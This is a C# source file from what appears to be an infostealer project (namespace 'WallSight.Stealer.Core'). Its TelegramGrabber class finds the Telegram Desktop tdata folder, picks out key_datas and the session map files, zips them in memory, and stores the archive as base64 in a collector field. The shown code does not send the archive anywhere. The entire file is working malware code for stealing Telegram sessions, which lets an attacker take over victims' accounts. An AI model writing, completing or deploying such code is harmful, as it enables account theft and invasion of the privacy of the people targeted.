using System.IO.Compression;

namespace WallSight.Stealer.Core
{
    public static class TelegramGrabber
    {
        public static void Extract()
        {
            try
            {
                string tdata = Path.Combine(
                    Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                    "Telegram Desktop",
                    "tdata"
                );
                if (!Directory.Exists(tdata))
                {
                    Collector.TelegramErrors.Add("Folder tdata doesn't exist");
                    return;
                }

                var entries = new List<string>();

                string keyPath = Path.Combine(tdata, "key_datas");
                if (!File.Exists(keyPath))
                {
                    Collector.TelegramErrors.Add($"{keyPath} file doesn't exist");
                    return;
                }
                entries.Add("key_datas");

                foreach (string dir in Directory.GetDirectories(tdata))
                {
                    string name = Path.GetFileName(dir);
                    if (name.Length != 16)
                        continue;

                    bool isHex = true;
                    for (int i = 0; i < name.Length; i++)
                    {
                        char c = name[i];
                        if (
                            !(
                                (c >= '0' && c <= '9')
                                || (c >= 'A' && c <= 'F')
                                || (c >= 'a' && c <= 'f')
                            )
                        )
                        {
                            isHex = false;
                            break;
                        }
                    }
                    if (!isHex)
                        continue;

                    string mapFile = Path.Combine(dir, "maps");
                    string sFile = Path.Combine(tdata, name + "s");
                    if (File.Exists(mapFile) && File.Exists(sFile))
                    {
                        entries.Add(Path.GetRelativePath(tdata, sFile));
                        entries.Add(Path.GetRelativePath(tdata, mapFile));
                    }
                }

                if (entries.Count <= 1) // 1 because only keydatas
                {
                    Collector.TelegramErrors.Add("There's no one valid session(missing maps/*s)");
                    return;
                }

                using (var ms = new MemoryStream())
                {
                    using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, true))
                    {
                        foreach (string rel in entries)
                        {
                            string full = Path.Combine(tdata, rel);
                            ZipArchiveEntry entry = zip.CreateEntry(rel, CompressionLevel.Optimal);
                            using (var entryStream = entry.Open())
                            using (var fs = File.OpenRead(full))
                            {
                                fs.CopyTo(entryStream);
                            }
                        }
                    }
                    Collector.TelegramSession = Convert.ToBase64String(ms.ToArray());
                }
            }
            catch (Exception ex)
            {
                Collector.TelegramErrors.Add(
                    $"[FATAL ERROR IN TRY CATCH] Stack Trace: {ex.Message}"
                );
            }
        }
    }
}
